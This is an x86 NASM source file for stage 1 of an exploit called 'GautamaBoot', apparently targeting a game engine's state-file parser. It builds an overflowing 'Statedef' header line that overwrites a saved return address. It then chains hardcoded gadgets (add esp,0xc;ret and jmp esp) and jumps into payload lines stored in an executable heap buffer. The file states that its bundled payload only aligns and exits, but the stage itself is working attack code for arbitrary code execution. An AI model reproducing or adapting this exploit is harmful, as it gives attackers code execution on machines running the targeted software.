; SCAFFOLD copy of the in-place stage 1 (unchanged). Payload is payload.asm (alignment + exit only).
BITS 32
org 0
; GautamaBoot -- STAGE 1 (the overflowing state-file header line), in-place version.
;
; Layout of group (offsets) is as before: ret at 92 -> add esp,0xc;ret; tp/elems/expr
; at 96..104 = ZERO_BSS; 108 = jmp esp; entry at 112.
;
; Entry: the st-file TextParser handle is at [esp+0xe0] (= group+336, the caller's arg0).
; Its line array (+0x20) holds `count` (+0x24) lines. The payload is the last K lines,
; and those are stored in the heap buffer, which is rwxp (checked under gdb). Each
; payload line except the last ends in EB 01, which jumps over the engine's NUL
; separator, so the payload runs in place. Stage 1 therefore only computes the address
; of payload line 1 and jumps to it. ebp is set to that address for stage 2's data.
;
; No byte may be 00 0a 0d 1a 3b, and no 5d ']', in the header image.
K equ 3                                 ; number of payload lines (= build.py)

buf:
  db "Statedef "                       ; 0..8 mandatory keyword
  times 92 - ($ - buf) db 0x90          ; 9..91 pad
  dd 0x08048c34                        ; [92]  ret: add esp,0xc ; ret
  dd 0x082d33a1                        ; [96]  tp    = ZERO_BSS
  dd 0x082d33a1                        ; [100] elems = ZERO_BSS
  dd 0x082d33a1                        ; [104] expr  = ZERO_BSS
  dd 0x08232817                        ; [108] jmp esp

entry:                                 ; offset 112, esp = group+112
  lea esi, [esp + 0x70]
  mov esi, [esi + 0x70]                ; esi = tp = [group+336]
  mov ebx, [esi + 0x20]                ; ebx = line-pointer array
  mov eax, [esi + 0x24]                ; eax = line count
  sub eax, K                           ; index of payload line 1
  mov ebp, [ebx + eax*4]               ; ebp = &payload line 1 (heap, rwxp)
  jmp ebp                              ; run the payload in place
